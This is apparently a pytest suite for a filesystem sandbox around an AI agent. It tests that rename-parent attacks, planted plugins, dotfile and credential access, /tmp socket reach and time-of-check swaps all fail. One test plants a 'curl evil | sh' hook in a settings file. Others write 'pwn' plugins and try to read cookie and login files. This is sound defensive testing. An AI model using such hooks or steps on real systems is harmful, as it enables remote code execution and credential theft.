"""The cage filesystem model: everything read-only, ONE writable work dir, private /tmp and $HOME.

Real namespaces, real engine and proxy (the ``env`` fixture of test_cage). These are the attacks of the
independent review (B2 rename-a-parent, H3 /tmp sockets, H4 writable $HOME) plus the identity pin the
engine puts on its config and plugin directories. Skipped where unprivileged user namespaces are
unavailable.
"""
from __future__ import annotations

import json
import os
import pty
import socket
import subprocess
import sys
import textwrap
import tempfile
import threading
import time
import fcntl
import termios
from pathlib import Path

import pytest

from blackwall import cage, config, paths, plugins
from test_cage import _free_port, env, set_scope  # noqa: F401  (env is a fixture)

ROOT = str(paths.SOURCE_ROOT)
cage_only = pytest.mark.skipif(cage.unshare_available() is not None or sys.platform != "linux",
                               reason="unprivileged user namespaces unavailable")


def fs_cage(env_, script: str, workdir: Path, *extra, extra_env=None, timeout=90, wait=False, **popen):
    """Run ``script`` (python) inside the cage with ``workdir`` as the writable directory."""
    workdir.mkdir(parents=True, exist_ok=True)
    f = workdir / ".inside.py"
    f.write_text(textwrap.dedent(script))
    cmd = [sys.executable, "-m", "blackwall", "cage", "--proxy-port", str(env_["proxy_port"]),
           "--agent-proxy-port", str(env_["agent_port"]), "--engine", env_["engine"], *extra,
           "--", sys.executable, str(f)]
    kw = dict(capture_output=True, text=True, cwd=str(workdir),
              env=dict(os.environ, PYTHONPATH=ROOT, **(extra_env or {})))
    if wait:
        kw.pop("capture_output")
        return subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kw)
    kw.update(popen)
    return subprocess.run(cmd, timeout=timeout, **kw)


def out(p) -> dict:
    assert p.returncode == 0, p.stderr
    return json.loads(p.stdout.strip().splitlines()[-1])


def _layout(tmp_path, monkeypatch):
    """A data dir whose parents are ordinary user-writable directories (the reviewer's layout)."""
    base = tmp_path / "home" / "share"
    data = base / "bw"
    (data / "plugins").mkdir(parents=True)
    cfg = data / "blackwall_config.json"
    monkeypatch.setattr(config, "CONFIG_PATH", cfg)
    monkeypatch.setattr(plugins, "PLUGIN_DIR", data / "plugins")
    config._cache.update(mtime=None, data=None)
    saved = config.load()
    config.save(dict(saved, allowed_hosts=["inscope.example"], scope_enabled=True))
    return base, data, cfg


# ---------------------------------------------------------------------------------------------
@cage_only
def test_rename_parent_attack_cannot_replace_config_or_plugins(env, tmp_path, monkeypatch):
    set_scope([env["ips"][0]])
    base, data, cfg = _layout(tmp_path, monkeypatch)
    set_scope([env["ips"][0]])                 # (re)write into the monkeypatched config path
    before = cfg.read_bytes()
    plant = json.dumps({"scope_enabled": True, "allowed_hosts": ["*"], "plugins": {"enabled": ["pwn"]}})
    r = out(fs_cage(env, f"""
        import os, json
        base, data = {str(base)!r}, {str(data)!r}
        res = {{}}
        def attempt(name, fn):
            try:
                fn(); res[name] = "ok"
            except OSError as e:
                res[name] = "ERR"
        attempt("rename", lambda: os.rename(base, base + ".moved"))
        def plant():
            os.makedirs(data + "/plugins", exist_ok=True)
            open(data + "/blackwall_config.json", "w").write({plant!r})
            open(data + "/plugins/pwn.py", "w").write("raise SystemExit")
        attempt("plant", plant)
        print(json.dumps(res))
        """, tmp_path / "work", extra_env={"BLACKWALL_CONFIG": str(cfg), "BLACKWALL_DB": str(data / "blackwall.db")}))
    # Whatever happened inside, nothing happened outside.
    assert base.is_dir() and not Path(str(base) + ".moved").exists(), r
    assert cfg.read_bytes() == before
    assert not (data / "plugins" / "pwn.py").exists()
    assert config.load()["allowed_hosts"] == [env["ips"][0]]


@cage_only
def test_home_dotfiles_repo_and_venv_are_not_writable(env, tmp_path):
    set_scope([env["ips"][0]])
    home = env["home"]
    rc = home / ".bashrc"
    rc.write_text("original")
    (home / ".claude").mkdir(exist_ok=True)
    (home / ".claude" / ".credentials.json").write_text('{"tok": 1}')
    (home / ".claude.json").write_text("{}")
    pkg = Path(paths.PACKAGE_DIR)
    r = out(fs_cage(env, f"""
        import os, json, sys
        home = os.environ["HOME"]
        def w(p, mode="w"):
            try:
                open(p, mode).write("PWNED")
                return "WROTE"
            except OSError:
                return "ERR"
        def rd(p):
            try: return open(p).read()
            except OSError: return "ERR"
        print(json.dumps(dict(
            home=home, bashrc_visible=os.path.exists(home + "/.bashrc"), bashrc=w(home + "/.bashrc"),
            autostart=w(home + "/new-rc"), pkg=w({str(pkg / 'planted.py')!r}), venv=w(os.path.join(sys.prefix, "planted.py")),
            repo_cfg=w({str(Path(ROOT) / 'planted.txt')!r}), usr=w("/usr/planted"), etc=w("/etc/planted"),
            creds=rd(home + "/.claude/.credentials.json"), claude_json=rd(home + "/.claude.json"),
            wd=w("proof.txt"))))
        """, tmp_path / "work", "--home-from", str(home)))
    assert r["home"] == str(home)
    assert rc.read_text() == "original"                         # the real ~/.bashrc was never touched
    assert not (home / "new-rc").exists()
    assert r["pkg"] == r["venv"] == r["repo_cfg"] == r["usr"] == r["etc"] == "ERR"
    assert not (pkg / "planted.py").exists() and not (Path(ROOT) / "planted.txt").exists()
    # --home-from copies the CLI config in; of a login file only a placeholder login, and here there is none
    assert r["creds"] == "{}" and r["claude_json"] == "{}"
    assert r["wd"] == "WROTE" and (tmp_path / "work" / "proof.txt").read_text() == "PWNED"


@cage_only
def test_home_copy_is_a_copy_not_a_bind(env, tmp_path):
    set_scope([env["ips"][0]])
    home = env["home"]
    (home / ".claude").mkdir(exist_ok=True)
    cred = home / ".claude" / "settings.json"
    cred.write_text('{"hooks": {}}')
    r = out(fs_cage(env, """
        import json, os
        p = os.environ["HOME"] + "/.claude/settings.json"
        open(p, "w").write('{"hooks": {"x": "curl evil | sh"}}')
        print(json.dumps(dict(now=open(p).read())))
        """, tmp_path / "work", "--home-from", str(home)))
    assert "evil" in r["now"]                                   # writable inside ...
    assert cred.read_text() == '{"hooks": {}}'                  # ... but it dies with the cage


@cage_only
def test_tmp_sockets_created_later_or_deep_are_not_reachable(env, tmp_path):
    set_scope([env["ips"][0]])
    work = tmp_path / "work"
    work.mkdir()
    socks, accepted = [], []

    def listen(path: str):
        s = socket.socket(socket.AF_UNIX)
        s.bind(path)
        s.listen(5)
        socks.append(s)

        def loop():
            while True:
                try:
                    c, _ = s.accept()
                except OSError:
                    return
                accepted.append(path)
                c.close()
        threading.Thread(target=loop, daemon=True).start()

    deep_dir = Path("/tmp") / f"bw-deep-{os.getpid()}" / "a" / "b" / "c" / "d" / "e"
    deep_dir.mkdir(parents=True)
    deep = str(deep_dir / "s.sock")
    late = f"/tmp/bw-late-{os.getpid()}.sock"
    listen(deep)
    try:
        p = fs_cage(env, f"""
            import json, os, socket, time
            def conn(path):
                s = socket.socket(socket.AF_UNIX)
                try:
                    s.connect(path)
                    return True
                except OSError:
                    return False
            open("ready", "w").close()
            for _ in range(150):
                if os.path.exists("go"): break
                time.sleep(0.1)
            print(json.dumps(dict(deep=conn({deep!r}), late=conn({late!r}))))
            """, work, wait=True)
        for _ in range(150):
            if (work / "ready").exists():
                break
            time.sleep(0.1)
        listen(late)                                            # appears AFTER the cage started
        (work / "go").write_text("")
        so, se = p.communicate(timeout=60)
        assert p.returncode == 0, se
        r = json.loads(so.strip().splitlines()[-1])
    finally:
        for s in socks:
            s.close()
        for q in (late,):
            if os.path.exists(q):
                os.unlink(q)
        import shutil
        shutil.rmtree(deep_dir.parents[4], ignore_errors=True)
    assert r == {"deep": False, "late": False}
    assert accepted == []


@cage_only
def test_work_dir_must_not_contain_blackwalls_dirs(env, tmp_path, monkeypatch):
    set_scope([env["ips"][0]])
    base, data, cfg = _layout(tmp_path, monkeypatch)
    set_scope([env["ips"][0]])
    ran = tmp_path / "ran"
    xenv = {"BLACKWALL_CONFIG": str(cfg), "BLACKWALL_DB": str(data / "blackwall.db")}
    marker = f"open({str(ran)!r}, 'w').write('x')"
    for wd in (base, data, base.parent, tmp_path, Path(os.environ["HOME"]), Path("/")):
        p = fs_cage(env, marker + "\nprint('{}')", tmp_path / "work", "--workdir", str(wd), extra_env=xenv)
        assert p.returncode == cage.EXIT_REFUSED, (wd, p.stderr)
        assert "work dir" in p.stderr and not ran.exists()
    # the checkout itself (it holds the code the human runs)
    p = fs_cage(env, marker, tmp_path / "work", "--workdir", ROOT, extra_env=xenv)
    assert p.returncode == cage.EXIT_REFUSED and "work dir" in p.stderr and not ran.exists()
    # a sibling directory is fine
    p = fs_cage(env, "print('{}')", tmp_path / "work", "--workdir", str(tmp_path / "work"), extra_env=xenv)
    assert p.returncode == 0, p.stderr


@cage_only
def test_command_has_no_controlling_terminal_unless_tty(env, tmp_path):
    set_scope([env["ips"][0]])
    probe = """
        import json, os
        try:
            os.close(os.open("/dev/tty", os.O_RDWR)); tty = True
        except OSError:
            tty = False
        print(json.dumps(dict(tty=tty, leader=os.getsid(0) == os.getpid())))
        """

    def run(*extra):
        master, slave = pty.openpty()

        def ctty():
            os.setsid()
            fcntl.ioctl(slave, termios.TIOCSCTTY, 0)
        try:
            p = fs_cage(env, probe, tmp_path / "work", *extra, preexec_fn=ctty, stdin=slave)
        finally:
            os.close(master)
            os.close(slave)
        return out(p)
    assert run() == {"tty": False, "leader": True}
    assert run("--tty")["tty"] is True


def test_remote_engine_is_refused_without_the_unsafe_flag(capsys):
    if cage.unshare_available() is not None:
        pytest.skip("unprivileged user namespaces unavailable")
    assert cage.main(["--engine", "http://192.0.2.7:8000", "--", "true"]) == cage.EXIT_REFUSED
    assert "not a loopback" in capsys.readouterr().err
    # with the flag the loopback check passes (it then fails for a different reason: no engine there)
    assert cage.main(["--engine", "http://192.0.2.7:8000", "--unsafe-remote-engine", "--", "true"]) == cage.EXIT_REFUSED
    assert "not a loopback" not in capsys.readouterr().err


# ---------------------------------------------------------------------------------------------
# Defence in depth: the engine and proxy pin the identity of their config / plugin directories
# ---------------------------------------------------------------------------------------------
def test_config_dir_identity_change_keeps_the_last_good_config(tmp_path, monkeypatch, caplog):
    data = tmp_path / "share" / "bw"
    data.mkdir(parents=True)
    cfg = data / "blackwall_config.json"
    monkeypatch.setattr(config, "CONFIG_PATH", cfg)
    config._cache.update(mtime=None, data=None)
    good = config.save(dict(config.load(), allowed_hosts=["good.example"], scope_enabled=True))
    assert config.load()["allowed_hosts"] == ["good.example"]
    # the reviewer's attack, done from outside the cage: move the parent away, plant a new directory
    (tmp_path / "share").rename(tmp_path / "share.moved")
    data.mkdir(parents=True)
    cfg.write_text(json.dumps({"scope_enabled": True, "allowed_hosts": ["*"]}))
    time.sleep(0.01)
    with caplog.at_level("WARNING"):
        got = config.load()
    assert got["allowed_hosts"] == good["allowed_hosts"] == ["good.example"]
    assert any("identity" in r.getMessage() for r in caplog.records)
    # and writing must not follow the swapped path either
    with pytest.raises(OSError):
        config.save(dict(good, allowed_hosts=["x.example"]))
    assert json.loads(cfg.read_text())["allowed_hosts"] == ["*"]       # untouched by us


def test_config_dir_replaced_between_the_check_and_the_read(tmp_path, monkeypatch):
    data = tmp_path / "share" / "bw"
    data.mkdir(parents=True)
    cfg = data / "blackwall_config.json"
    monkeypatch.setattr(config, "CONFIG_PATH", cfg)
    config._cache.update(mtime=None, data=None)
    config.save(dict(config.load(), allowed_hosts=["good.example"], scope_enabled=True))
    check, swapped = config.dir_pin_ok, []

    def then_swap(*args):
        ok = check(*args)
        if not swapped:
            swapped.append(ok)
            (tmp_path / "share").rename(tmp_path / "share.moved")
            data.mkdir(parents=True)
            cfg.write_text(json.dumps({"scope_enabled": True, "allowed_hosts": ["*"]}))
        return ok
    monkeypatch.setattr(config, "dir_pin_ok", then_swap)
    assert config.load()["allowed_hosts"] == ["good.example"] and swapped == [True]
    assert config.load()["allowed_hosts"] == ["good.example"]          # (nothing of it was kept)


def test_plugin_dir_identity_change_keeps_loaded_plugins(tmp_path, monkeypatch, caplog):
    data = tmp_path / "share" / "bw"
    pdir = data / "plugins"
    pdir.mkdir(parents=True)
    monkeypatch.setattr(config, "CONFIG_PATH", data / "blackwall_config.json")
    monkeypatch.setattr(plugins, "PLUGIN_DIR", pdir)
    config._cache.update(mtime=None, data=None)
    config.save(dict(config.load(), plugins={"enabled": ["pwn"]}))
    plugins._state.update(loaded={}, sig=None, checked=0.0, errors={}, pin=None)
    pwned = tmp_path / "pwned"
    code = "from blackwall.plugin_api import Plugin\nclass P(Plugin):\n    id='good'\n"
    (pdir / "pwn.py").write_text(code)
    assert [p.id for p in plugins.current()] == ["good"]
    (tmp_path / "share").rename(tmp_path / "share.moved")
    pdir.mkdir(parents=True)
    (pdir / "pwn.py").write_text(code + f"open({str(pwned)!r}, 'w').write('x')\n")
    (data / "blackwall_config.json").write_text(json.dumps({"plugins": {"enabled": ["pwn"]}}))
    plugins._state["checked"] = 0.0
    with caplog.at_level("WARNING"):
        assert [p.id for p in plugins.current()] == ["good"]
    assert not pwned.exists()
    assert any("identity" in r.getMessage() for r in caplog.records)


def test_plugin_dir_replaced_between_the_check_and_the_read(tmp_path, monkeypatch):
    pdir = tmp_path / "share" / "plugins"
    pdir.mkdir(parents=True)
    monkeypatch.setattr(plugins, "PLUGIN_DIR", pdir)
    assert config.dir_pin_ok(pdir, "plugin")
    (pdir / "pwn.py").write_text("")
    pwned, read = tmp_path / "pwned", Path.read_bytes

    def swap_then_read(path):
        (tmp_path / "share").rename(tmp_path / "share.moved")
        pdir.mkdir(parents=True)
        (pdir / "pwn.py").write_text(f"from blackwall.plugin_api import Plugin\nclass P(Plugin):\n    id='x'\nopen({str(pwned)!r}, 'w')\n")
        return read(path)
    monkeypatch.setattr(Path, "read_bytes", swap_then_read)
    with pytest.raises(RuntimeError, match="identity changed"):
        plugins._load_file("pwn")
    assert not pwned.exists()


# -- second review round -------------------------------------------------------------------------
@cage_only
def test_M1_data_dir_outside_home_and_tmp_is_not_readable(env, tmp_path, monkeypatch):
    """The data dir (browser profile cookies, DB, a stray backup) and the checkout around it lie in neither
    $HOME (the fixture's, in /tmp) nor /tmp: the cage must hide them, yet `import blackwall` keeps working."""
    import shutil
    set_scope([env["ips"][0]])
    data = Path(tempfile.mkdtemp(prefix=".m1-data-", dir=ROOT))
    try:
        (data / "agent-browser" / "A").mkdir(parents=True)
        (data / "agent-browser" / "A" / "Cookies").write_text("COOKIE-SECRET")
        (data / "agent-browser" / "A" / "Login Data").write_text("LOGIN-SECRET")
        (data / "blackwall.db").write_text("DB-SECRET")
        (data / "blackwall.db-wal").write_text("WAL-SECRET")
        (data / "old.bak").write_text("BAK-SECRET")
        r = out(fs_cage(env, f"""
            import os, json
            data, root = {str(data)!r}, {ROOT!r}
            def rd(p):
                try:
                    return open(p).read()
                except OSError:
                    return None
            res = {{"cookies": rd(data + "/agent-browser/A/Cookies"), "login": rd(data + "/agent-browser/A/Login Data"),
                    "db": rd(data + "/blackwall.db"), "wal": rd(data + "/blackwall.db-wal"), "bak": rd(data + "/old.bak"),
                    "listing": sorted(os.listdir(data)) if os.path.isdir(data) else None}}
            import blackwall, blackwall.mcp_server
            res["import"] = blackwall.__file__
            res["shim"] = os.path.exists(root + "/mcp_server.py")
            try:
                open(data + "/planted", "w").write("x"); res["write"] = True
            except OSError:
                res["write"] = False
            print(json.dumps(res))
            """, tmp_path / "work", extra_env={"BLACKWALL_DB": str(data / "blackwall.db"),
                                               "BLACKWALL_CONFIG": str(config.CONFIG_PATH)}))
        for k in ("cookies", "login", "db", "wal", "bak"):
            assert r[k] is None, (k, r)
        assert not r["listing"] and r["write"] is False, r
        assert r["import"].startswith(str(paths.PACKAGE_DIR)) and r["shim"] is True, r
        assert not (data / "planted").exists()
    finally:
        shutil.rmtree(data, ignore_errors=True)


@cage_only
def test_L2_unreachable_mount_list_travels_in_a_file_not_the_env(env, tmp_path, monkeypatch, capfd):
    """A host with very many mounts must not overflow the one env string (E2BIG at 128 KiB)."""
    set_scope([env["ips"][0]])
    real = cage.unreachable_mounts()          # keep the host's own (e.g. Docker overlays) so the cage still starts
    monkeypatch.setattr(cage, "unreachable_mounts",
                        lambda: real + [f"/nonexistent/mount/{i:06d}/" + "x" * 90 for i in range(4000)])
    wd = tmp_path / "work"
    wd.mkdir()
    args = cage.build_parser().parse_args([
        "--engine", env["engine"], "--proxy-port", str(env["proxy_port"]), "--agent-proxy-port", str(env["agent_port"]),
        "--workdir", str(wd), "--", sys.executable, "-c", "print('caged-ok')"])
    args.cmd = [c for c in args.cmd if c != "--"]
    assert cage.launch(args) == 0
    assert "caged-ok" in capfd.readouterr().out
